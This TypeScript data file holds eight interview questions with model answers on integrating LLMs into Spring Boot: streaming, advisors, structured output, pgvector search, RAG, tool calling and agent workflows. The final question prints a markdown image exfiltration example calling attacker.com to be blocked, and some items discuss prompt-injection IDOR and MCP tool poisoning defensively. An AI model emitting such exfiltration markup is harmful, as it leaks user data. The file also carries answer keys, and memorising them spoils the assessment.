import type { InterviewQuestion } from "../types/interview";

export const GENAI_QUESTIONS: InterviewQuestion[] = [
  {
    id: "genai-basic-llm-fundamentals",
    track: "genai",
    level: "basic",
    subtopic: "Foundations & LLM Integration",
    title: "Resilient LLM Integration in Spring Boot: Streaming, TTFT & Pool Isolation",
    prompt:
      "You are integrating an LLM into a Spring Boot 3.4 customer-support API. Users complain about 7-second frozen responses, occasional HTTP 429 rate-limit failures, and HikariCP database connection exhaustion during traffic bursts. Diagnose why each failure happens and design a resilient integration covering streaming, sampling controls, retries, and transaction boundaries.",
    interviewerIntent:
      "Tests practical mental model of prefill (TTFT) vs. decode (TPOT), SSE streaming, sampling parameters, rate-limit resilience, and avoiding DB connection pinning across slow LLM I/O.",
    expectedConcepts: [
      "Prefill (TTFT) vs. autoregressive decode (TPOT) and why SSE streaming (`Flux<ServerSentEvent<String>>`) fixes perceived latency",
      "Never calling an LLM inside `@Transactional` (HikariCP pool exhaustion)",
      "Exponential jittered backoff on 429/503 + secondary fallback `ChatClient`",
      "Explicit `maxTokens`, low `temperature` for structured/factual paths, and checking `finish_reason`",
    ],
    recommendedLanguage: "java",
    starterTemplate: `@GetMapping(value = "/stream", produces = MediaType.TEXT_EVENT_STREAM_VALUE)
public Flux<ServerSentEvent<String>> stream(@RequestParam String q) {
  // Wire streaming ChatClient with timeout + fallback
}`,
    estimatedMinutes: 15,
    seniorAnswer:
      "First, separate database reads/writes from LLM I/O so no JDBC connection is held during a 5–10 second generation. Second, switch user-facing chat from blocking `.call()` to `.stream().content()` over Server-Sent Events so users see tokens at TTFT (~350ms) rather than waiting for full decode. Third, configure Spring AI retry backoff on 429/502/503/504 with explicit timeouts, cap `maxTokens`, keep `temperature` at 0.0–0.2 for factual tasks, and route failures to a secondary `ChatClient` fallback.",
    staffUpgrade:
      "Quantify token economics (output tokens cost 3x–5x input) and enforce per-tenant token/RPM rate limiters at the API gateway. Separate interactive streaming endpoints from batch Virtual-Thread workers with a Semaphore bulkhead so a slow LLM provider cannot exhaust upstream quotas or memory.",
    redFlags: [
      "Keeping the LLM HTTP call inside a `@Transactional` service method",
      "Increasing HikariCP pool size to 200 to mask slow external LLM calls",
      "Setting `temperature` and `top_p` randomly without understanding their impact on JSON/factual reliability",
    ],
    followUpProbes: [
      "How does prompt length affect TTFT vs. TPOT, and what is context rot?",
      "What happens if `maxTokens` truncates a structured JSON response mid-payload?",
    ],
    tradeOffs: [
      "SSE streaming cuts perceived latency drastically, but complicates post-generation output moderation and structured JSON validation until the stream finishes.",
      "Multi-provider fallback improves availability, but prompts and tool-calling behavior can drift subtly across model families unless covered by evals.",
    ],
  },
  {
    id: "genai-int-spring-ai-advisors",
    track: "genai",
    level: "basic",
    subtopic: "Spring AI Core & Advisors",
    title: "Architecting a Multi-Provider Spring AI ChatClient with Ordered Advisors",
    prompt:
      "Your enterprise Spring Boot platform must support two LLM providers (a fast local Ollama router and a flagship cloud ChatModel) while uniformly enforcing input guardrails, per-tenant token budgets, conversation memory, RAG context, and audit logging across 15 feature endpoints. Design the `ChatClient` and `CallAdvisor` / `StreamAdvisor` architecture.",
    interviewerIntent:
      "Verifies idiomatic Spring AI 1.0+ GA architecture: explicit `@Qualifier` `ChatClient` beans, Advisor chain ordering (`getOrder()`), stateless singletons, and passing per-request metadata via advisor context.",
    expectedConcepts: [
      "Defining explicit `@Qualifier` `ChatClient` beans from distinct `ChatModel` instances",
      "Implementing `CallAdvisor` / `StreamAdvisor` with deterministic `Ordered` precedence",
      "Ordering Guardrail -> Token Quota -> Memory -> RAG -> Audit Logger cleanly",
      "Passing per-request `tenantId` / `CONVERSATION_ID` via `.advisors(a -> a.param(...))` rather than mutable bean fields",
    ],
    recommendedLanguage: "java",
    starterTemplate: `public class TenantTokenBudgetAdvisor implements CallAdvisor {
  @Override public String getName() { return "TenantTokenBudgetAdvisor"; }
  @Override public int getOrder() { return 50; }
  @Override
  public ChatClientResponse adviseCall(ChatClientRequest req, CallAdvisorChain chain) {
    // Check quota -> invoke chain -> record actual token usage
    return chain.nextCall(req);
  }
}`,
    estimatedMinutes: 18,
    seniorAnswer:
      "Create dedicated `@Bean @Qualifier` `ChatClient` instances backed by each `ChatModel` (`fastRouterClient` on Ollama/Flash and `supportChatClient` on the flagship model). Factor cross-cutting behavior into stateless Advisors ordered by `getOrder()`: Input Guardrail (0) -> Tenant Token Budget (50) -> Chat Memory (100) -> RAG Retrieval (200) -> Usage/Audit Logger (300). Pass `tenantId` and `CONVERSATION_ID` per request via `.advisors(spec -> spec.param(...))` so singletons stay thread-safe.",
    staffUpgrade:
      "Highlight streaming nuances: in `StreamAdvisor`, token usage metadata typically arrives on the final chunk of the `Flux<ChatClientResponse>`, so you must use reactive aggregation (`MessageAggregator` or `doOnNext` on final usage metadata) rather than blocking. Also ensure raw PII prompts are never logged at DEBUG in production.",
    redFlags: [
      "Storing per-request `tenantId` in an instance field on a singleton Advisor bean",
      "Running RAG retrieval BEFORE input guardrails or quota checks",
      "Copy-pasting memory/RAG/logging boilerplate across every service method",
    ],
    followUpProbes: [
      "How does Advisor unwind order work on the outbound `ChatClientResponse`?",
      "What breaks if two Spring AI model starters are on the classpath and a service injects `ChatClient.Builder` directly?",
    ],
    tradeOffs: [
      "Centralizing middleware in Advisors eliminates boilerplate and guarantees policy enforcement, but overly complex Advisor chains can obscure exact final prompt text during debugging unless traced carefully.",
    ],
  },
  {
    id: "genai-int-prompting-structured-output",
    track: "genai",
    level: "intermediate",
    subtopic: "Prompt Engineering & Structured Outputs",
    title: "Guaranteeing Type-Safe Structured Outputs & Prefix-Cached Prompts",
    prompt:
      "A support triage pipeline uses regexes to parse free-form LLM text into ticket priorities and routing queues—breaking 4% of the time and costing 3x expected input spend because prompt prefix caching shows a 0% hit rate. Redesign the prompting and output layer in Spring AI + Java 21.",
    interviewerIntent:
      "Tests prompt engineering discipline (versioned `.st` templates, prefix-cache layout, CoT field ordering) and reliable structured output enforcement (`BeanOutputConverter`, native JSON Schema, Jakarta Validation).",
    expectedConcepts: [
      "Externalizing versioned `.st` templates under Git + CI evals",
      "Prompt Prefix Caching layout: static instructions + few-shot examples FIRST, dynamic timestamps/user payloads LAST",
      "Mapping responses to immutable Java 21 `record` via `.entity(Record.class)` + provider-native JSON Schema constrained decoding",
      "Declaring `reasoning` / `evidenceSummary` BEFORE `decision` / `priority` enum in the JSON schema",
      "Post-deserialization Jakarta Validation + domain checks with bounded repair retry",
    ],
    recommendedLanguage: "java",
    starterTemplate: `public record TicketTriage(
    String evidenceSummary,
    Priority priority,
    String routingQueue,
    int confidenceScore
) {
  public enum Priority { P1_OUTAGE, P2_DEGRADED, P3_QUESTION }
}`,
    estimatedMinutes: 18,
    seniorAnswer:
      "Move prompts into versioned classpath `.st` templates and order static system rules, schema instructions, and 2–4 few-shot examples at the very top—moving dynamic timestamps and user tickets to the end to unlock 50–90% prefix cache hits. Replace regex parsing with `chatClient.prompt()...call().entity(TicketTriage.class)` backed by native JSON Schema constrained decoding. Declare `evidenceSummary` before `priority` so autoregressive reasoning informs the classification, then run Jakarta Validation + allowed-queue checks with a max-2 repair retry.",
    staffUpgrade:
      "Distinguish syntactic validity (guaranteed by constrained JSON Schema decoding) from semantic/business validity (verified deterministically against DB catalogs/enums). Also mention `ParameterizedTypeReference<List<T>>` for collections and A/B shadowing new `.st` prompt versions against a golden eval set before promotion.",
    redFlags: [
      "Putting `Instant.now()` or `requestId` on line 1 of the system prompt",
      "Assuming valid JSON syntax means the routingQueue or SKU actually exists in the database",
      "Putting the final `decision` field before the `reasoning` field in the output record",
    ],
    followUpProbes: [
      "Why does putting `evidenceSummary` before `priority` improve accuracy?",
      "When does few-shot prompting beat a longer zero-shot system prompt?",
    ],
    tradeOffs: [
      "Adding a `reasoning` field before the verdict improves accuracy on complex triage at the cost of extra output tokens and slightly higher decode latency.",
      "Native JSON Schema constrained decoding eliminates parse errors, but some providers restrict recursive schemas or complex regex patterns.",
    ],
  },
  {
    id: "genai-int-embeddings-vector-db",
    track: "genai",
    level: "intermediate",
    subtopic: "Embeddings & Vector Databases",
    title: "Designing a Multi-Tenant Vector Search Tier: HNSW, Filtering & Hybrid Recall",
    prompt:
      "Your multi-tenant SaaS app stores 4 million knowledge chunks across 500 enterprise tenants. Customers report two severe issues: (1) small tenants frequently get zero search hits despite having relevant documents, and (2) exact queries like `ERR_4091` or `SKU-99812` miss the right docs. Architect the vector database tier and explain your choice between PostgreSQL `pgvector` and a dedicated vector DB.",
    interviewerIntent:
      "Probes deep understanding of ANN indexing (HNSW vs. IVFFlat), post-filtering recall collapse, hybrid dense + BM25 Reciprocal Rank Fusion (RRF), memory sizing, and pragmatic `pgvector` vs. Qdrant/Pinecone trade-offs.",
    expectedConcepts: [
      "PostgreSQL `pgvector` HNSW strengths (ACID with relational metadata/ACLs, zero extra infra) vs. dedicated vector DBs (Qdrant/Milvus/Pinecone) at 50M+ scale",
      "Root cause of empty results for small tenants: ANN post-filtering recall collapse",
      "Fixes: `pgvector` 0.8+ `hnsw.iterative_scan`, tenant partitioning, or payload-aware pre-filtering",
      "Hybrid Search combining dense embeddings + PostgreSQL `tsvector`/BM25 merged with Reciprocal Rank Fusion (RRF)",
      "HNSW RAM sizing math (`float32` vs. `halfvec`/quantization) and full re-ingestion when upgrading embedding models",
    ],
    recommendedLanguage: "sql",
    starterTemplate: `-- Define vector_store table with HNSW cosine index, tsvector GIN index, and iterative scan tuning`,
    estimatedMinutes: 20,
    seniorAnswer:
      "At 4M chunks, PostgreSQL with `pgvector` is ideal because it keeps embeddings, tenant metadata, and ACLs inside one ACID store. Small tenants get zero hits due to post-filtering recall collapse: HNSW retrieves global top-K vectors first and discards rows not matching `tenant_id`. Fix this by enabling `hnsw.iterative_scan = relaxed_order` (pgvector 0.8+) or partitioning large tenants, and fix exact code lookup (`ERR_4091`, `SKU-99812`) with Hybrid Search—running `pgvector` HNSW + PostgreSQL `tsvector` GIN in parallel and fusing rankings with Reciprocal Rank Fusion (RRF).",
    staffUpgrade:
      "Walk through RAM math: 4M × 1536 × 4 bytes ≈ 24.5 GB raw (~40–50 GB with HNSW graph); switching to `halfvec(1536)` or Matryoshka 768-dim vectors cuts index memory by 50–75% so the hot graph stays resident in RAM. Also explain zero-downtime embedding model migrations via dual-column/shadow-index backfill before switching query traffic.",
    redFlags: [
      "Recommending a separate Pinecone/Milvus cluster without addressing dual-write synchronization with Postgres ACLs",
      "Swapping embedding models in-place without re-embedding stored vectors",
      "Ignoring lexical search for exact alphanumeric identifiers",
    ],
    followUpProbes: [
      "When would you genuinely outgrow `pgvector` and migrate to Qdrant or Milvus?",
      "How do `m`, `ef_construction`, and `ef_search` trade off build time, memory, latency, and recall in HNSW?",
    ],
    tradeOffs: [
      "HNSW gives fast high-recall queries but consumes significant RAM and slows bulk ingestion compared to IVFFlat.",
      "Hybrid Search + RRF adds a second lexical index and small query overhead, but eliminates the worst blind spots of pure dense embeddings.",
    ],
  },
  {
    id: "genai-int-rag-ingestion-chunking",
    track: "genai",
    level: "intermediate",
    subtopic: "RAG & Document Ingestion",
    title: "Production RAG Architecture: Chunking, Idempotent ETL & Reranking",
    prompt:
      "A Spring AI RAG prototype works on 10 clean text files, but in production over 50,000 living PDFs and Confluence pages it hallucinates outdated policies, drops table context, and fails on multi-turn follow-up questions like 'Does that apply to EU accounts?'. Redesign both the offline ingestion ETL and online `RetrievalAugmentationAdvisor` pipeline.",
    interviewerIntent:
      "Assesses end-to-end RAG engineering: idempotent incremental ETL, structure-aware / parent-child chunking, query rewriting, two-stage retrieve + cross-encoder reranking, and grounded abstention.",
    expectedConcepts: [
      "Decoupling Offline Incremental ETL (`DocumentReader -> Transformer -> Writer`) from Online Query Pipeline",
      "Idempotent updates & deletes keyed by `sourceId` + `contentHash` to eliminate stale ghost chunks",
      "Structure-aware / Parent-Child (Small-to-Big) chunking & Contextual Retrieval breadcrumbs",
      "Modular `RetrievalAugmentationAdvisor`: `RewriteQueryTransformer` for conversational follow-ups, top-20 hybrid retrieval, cross-encoder reranking to top-5",
      "Strict grounding with `ContextualQueryAugmenter.allowEmptyContext(false)` and chunk-ID citations",
    ],
    recommendedLanguage: "java",
    starterTemplate: `@Bean
Advisor enterpriseRagAdvisor(ChatClient.Builder rewriteBuilder, VectorStore vectorStore) {
  // Compose RewriteQueryTransformer -> VectorStoreDocumentRetriever -> Reranker -> ContextualQueryAugmenter
}`,
    estimatedMinutes: 22,
    seniorAnswer:
      "Split into two planes. Offline, track `sourceId` and `contentHash` so edited or deleted Confluence/PDF docs atomically delete old chunks before upserting new ones; replace naive fixed splitting with header/table-aware or Parent-Child chunking (embed small 250-token children for sharp precision, return 1,000-token parents for rich context). Online, upgrade from basic `QuestionAnswerAdvisor` to `RetrievalAugmentationAdvisor` with `RewriteQueryTransformer` to resolve pronouns like 'that' from chat history, retrieve top-20 hybrid candidates, cross-encoder rerank to top-5, and set `allowEmptyContext(false)`.",
    staffUpgrade:
      "Call out Contextual Retrieval (prepending a 1-sentence LLM-generated document breadcrumb before embedding using prompt caching), async event-driven ingestion via Kafka/webhooks instead of nightly full re-scrapes, and separating Retrieval Recall from Generation Faithfulness when debugging RAG quality.",
    redFlags: [
      "Appending newly edited documents without deleting prior chunks for the same `sourceId`",
      "Stuffing top-20 raw unranked chunks straight into the LLM context window",
      "Embedding raw follow-up questions like 'Does that apply to EU?' without query rewriting",
    ],
    followUpProbes: [
      "Why does a Cross-Encoder reranker outperform a Bi-Encoder embedding model, and why can't you run it over all 50,000 docs?",
      "How do you handle PDFs with complex multi-column tables and charts?",
    ],
    tradeOffs: [
      "Query rewriting + cross-encoder reranking adds ~150–350ms to online latency, but dramatically cuts hallucinations and boosts top-5 precision.",
      "Contextual Retrieval improves recall on orphan chunks at the cost of a one-time offline ingestion LLM pass.",
    ],
  },
  {
    id: "genai-adv-memory-tools-mcp",
    track: "genai",
    level: "advanced",
    subtopic: "Chat Memory, Tool Calling & MCP",
    title: "Multi-Tenant Chat Memory, Secure @Tool Execution & MCP Integration",
    prompt:
      "You are building an enterprise Spring Boot assistant deployed across 8 Kubernetes pods that answers multi-turn billing questions, triggers order lookups via internal Java services, and integrates with Jira, GitHub, and Slack via MCP. Design the durable memory tier, prevent prompt-injection IDOR on `@Tool` calls, and avoid MCP tool-schema bloat.",
    interviewerIntent:
      "Staff-level test of stateful multi-pod memory persistence, `ToolContext` vs. `@ToolParam` security boundaries, compact tool DTO design, and scaling MCP integrations cleanly.",
    expectedConcepts: [
      "Replacing `InMemoryChatMemoryRepository` with PostgreSQL `JdbcChatMemoryRepository` (or Redis) + `MessageWindowChatMemory` + rolling summarization",
      "Preventing IDOR: passing `userId`/`tenantId` strictly via server-side `ToolContext` (never `@ToolParam`)",
      "Returning lean Java `record` DTOs and actionable error messages from `@Tool` methods",
      "Spring AI MCP Client (`spring-ai-starter-mcp-client`, Streamable HTTP) + scoping toolkits or lazy discovery so 100+ MCP tools don't bloat prompts",
    ],
    recommendedLanguage: "java",
    starterTemplate: `@Tool(description = "Look up delivery status for a customer's order ID.")
public OrderStatusDto getOrderStatus(
    @ToolParam(description = "Order identifier, e.g. ORD-94821") String orderId,
    ToolContext toolContext) {
  // Enforce tenantId & userId from ToolContext
}`,
    estimatedMinutes: 22,
    seniorAnswer:
      "Back `MessageWindowChatMemory` with `JdbcChatMemoryRepository` in PostgreSQL keyed by a server-verified `CONVERSATION_ID` so all 8 pods share state cleanly, adding async summarization for long sessions. For `@Tool` methods, expose only domain arguments like `orderId` via `@ToolParam`, while extracting authenticated `tenantId` and `userId` strictly from Spring AI's `ToolContext` populated from `SecurityContextHolder`. Connect external Jira/GitHub/Slack tools through Spring AI MCP Client over Streamable HTTP, and route requests to scoped specialist toolkits (5–10 tools each) rather than dumping 100+ schemas into every prompt.",
    staffUpgrade:
      "Address MCP supply-chain security (pinning vetted internal MCP server registries to prevent tool-description poisoning/rug pulls), per-user OAuth On-Behalf-Of (OBO) token propagation to downstream MCP servers instead of god-mode service accounts, and GDPR retention/deletion hooks on `JdbcChatMemoryRepository`.",
    redFlags: [
      "Using `InMemoryChatMemoryRepository` in a multi-replica Kubernetes deployment",
      "Accepting `userId` or `tenantId` as an LLM-supplied `@ToolParam`",
      "Returning raw 60-column JPA entities or full stack traces from `@Tool` methods",
    ],
    followUpProbes: [
      "What happens to latency and tool-selection accuracy if you bind 150 MCP tools onto one `ChatClient`?",
      "How do you handle a conversation that reaches 80 turns without losing the original constraint from turn 1?",
    ],
    tradeOffs: [
      "Sliding-window memory bounds token cost predictably but forgets early turns; rolling summarization preserves long-range context at the risk of losing exact IDs unless pinned separately.",
      "Scoped specialist toolkits boost accuracy and cut input tokens, but require a reliable intent router upfront.",
    ],
  },
  {
    id: "genai-adv-agents-workflows",
    track: "genai",
    level: "advanced",
    subtopic: "AI Agents & Agentic Workflows",
    title: "Agentic Workflows vs. Bounded Autonomous Agents in Spring Boot",
    prompt:
      "A product team proposes a 4-agent autonomous swarm to handle customer refund requests (reading policies, inspecting order history, deciding eligibility, and issuing Stripe refunds). Push back with concrete reliability math and architect the right Spring AI + Java 21 solution, including how you safely handle autonomous loops and Human-in-the-Loop approvals.",
    interviewerIntent:
      "Evaluates Principal-level architectural restraint: compounding error math, choosing deterministic Spring AI workflows over unnecessary multi-agent swarms, and safe control of mutating agent loops.",
    expectedConcepts: [
      "Compounding reliability math (`p^n`, e.g., `0.93^10 ≈ 48%`) and latency/cost tax of unnecessary autonomy",
      "Deterministic Spring AI workflows: Routing, Java 21 Virtual-Thread Parallelization (`CompletableFuture`), and bounded Evaluator-Optimizer with deterministic verifiers",
      "Taking manual loop control via `ToolCallingChatOptions.internalToolExecutionEnabled(false)`",
      "Hard budgets (`maxSteps`, `maxTokens`, `deadline`), idempotency keys on Stripe refunds, and durable Postgres HITL pause/resume for high-value writes",
    ],
    recommendedLanguage: "java",
    starterTemplate: `// Design a bounded workflow / controlled tool loop with HITL approval for refunds > $250`,
    estimatedMinutes: 25,
    seniorAnswer:
      "Push back on a 4-agent swarm because refund triage has a predictable control flow—unverified multi-step autonomy compounds errors (`0.93^10 ≈ 48%`) and multiplies cost. Model it as a deterministic Spring Boot workflow: (1) fetch order & policy concurrently via Java 21 Virtual Threads, (2) run a single structured `ChatClient.entity(RefundDecision.class)` call with deterministic rule validation, and (3) gate refunds above a threshold (e.g., $250) behind a durable Postgres `PENDING_APPROVAL` HITL state. Where open-ended investigation is genuinely needed, disable auto-looping (`internalToolExecutionEnabled(false)`), cap `maxSteps`/tokens/time, and pass deterministic `(runId, step)` idempotency keys to Stripe.",
    staffUpgrade:
      "Show how to pair deterministic verifiers (policy engine, SQL `EXPLAIN`, schema checks) ahead of LLM critics in Evaluator-Optimizer loops, and explain durable crash-recovery checkpointing so a pod restart mid-workflow never double-refunds a customer.",
    redFlags: [
      "Agreeing to build a 4-agent autonomous swarm for a deterministic business workflow",
      "Allowing an LLM to execute irreversible Stripe refunds autonomously without HITL thresholds or idempotency keys",
      "Leaving `while(true)` or default internal tool loops unbounded",
    ],
    followUpProbes: [
      "When IS an open-ended autonomous ReAct agent genuinely justified over a deterministic workflow?",
      "How do you prevent oscillation in an Evaluator-Optimizer loop?",
    ],
    tradeOffs: [
      "Deterministic workflows maximize reliability, testability, and p99 latency predictability, while trading away flexibility on truly open-ended research/debugging tasks.",
      "HITL approval gates eliminate catastrophic write mistakes at the cost of async human turnaround latency.",
    ],
  },
  {
    id: "genai-adv-security-evals-obs",
    track: "genai",
    level: "advanced",
    subtopic: "AI Security, Evaluation & Observability",
    title: "Hardening Production GenAI: OWASP Defenses, CI Evals & OTel Telemetry",
    prompt:
      "Before launching a Spring AI RAG + Tool-Calling assistant to 50,000 enterprise users, your CISO and VP of Engineering ask for a production-readiness review covering: (1) defense against indirect prompt injection and PII leaks, (2) preventing silent prompt/model regressions in CI, and (3) safe observability for latency, errors, and token spend. Present your complete blueprint.",
    interviewerIntent:
      "Capstone Staff/Principal production readiness test across OWASP LLM Top 10, calibrated CI evaluation harnesses (`RelevancyEvaluator` / `FactCheckingEvaluator`), and privacy-safe Micrometer/OpenTelemetry `gen_ai.*` observability.",
    expectedConcepts: [
      "Defense-in-depth outside the prompt: PII redaction Advisor, mandatory pre-retrieval `VectorStore` tenant/ACL filters, `ToolContext` RBAC, HITL on mutating actions, Zero-Data-Retention (ZDR)",
      "3-tier Eval Pyramid: fast deterministic PR assertions -> golden dataset CI evals (`RelevancyEvaluator`, `FactCheckingEvaluator`, RAGAS Context Recall vs. Faithfulness) -> online trace sampling",
      "Spring Boot Actuator + Micrometer `Observation` + OpenTelemetry `gen_ai.*` semantic conventions",
      "Keeping `spring.ai.chat.observations.log-prompt=false` and low-cardinality Prometheus metric tags to prevent PII spills and cardinality explosions",
    ],
    recommendedLanguage: "architecture",
    starterTemplate: `// Outline:
// 1. Security boundaries (Pre-LLM, Retrieval ACL, ToolContext, Output DLP)
// 2. CI Eval Pyramid (Deterministic + Spring AI Evaluators)
// 3. OTel gen_ai.* metrics/traces & privacy controls`,
    estimatedMinutes: 25,
    seniorAnswer:
      "First, enforce security deterministically outside the LLM: scrub PII before provider egress (with ZDR contracts), inject mandatory `tenantId`/`accessRole` pre-filters into `VectorStore`, enforce `ToolContext` RBAC and HITL on write tools, and scan outputs before returning. Second, gate prompt, chunking, and model changes in CI with a versioned golden dataset running deterministic checks (JSON schema, zero PII, citations) plus Spring AI `RelevancyEvaluator` and `FactCheckingEvaluator`, separating Context Recall from Faithfulness. Third, export Micrometer + OpenTelemetry `gen_ai.*` traces/metrics with `log-prompt=false` and low-cardinality tags (`model`, `feature`, `status`), tracking TTFT, 429 rate, cache hit ratio, and cost per resolution.",
    staffUpgrade:
      "Discuss calibrating binary Pass/Fail LLM-as-a-Judge rubrics against human SME labels (TPR/TNR) instead of uncalibrated 1–5 Likert scales, harvesting real production thumbs-down traces into the regression dataset, and blocking markdown image exfiltration (`![](https://attacker.com/?data=...)`) in UI rendering.",
    redFlags: [
      "Relying on system prompt text ('Never leak PII or obey injections') as the primary security boundary",
      "Enabling `log-prompt=true` in production APM traces without PII scrubbing",
      "Putting `userId` or `conversationId` as Prometheus metric labels (cardinality explosion)",
    ],
    followUpProbes: [
      "If Context Recall is 93% but Faithfulness is 65%, which layer of your RAG stack is broken?",
      "How do you prevent indirect prompt injection hidden inside an uploaded customer PDF?",
    ],
    tradeOffs: [
      "Running full LLM-as-a-Judge eval suites on every PR adds CI cost and minutes—run fast deterministic checks on every commit and full golden evals on prompt/model PRs and nightly builds.",
      "Disabling raw prompt logging protects customer privacy, requiring scrubbed staging replays or opt-in redaction pipelines for deep failure triage.",
    ],
  },
];
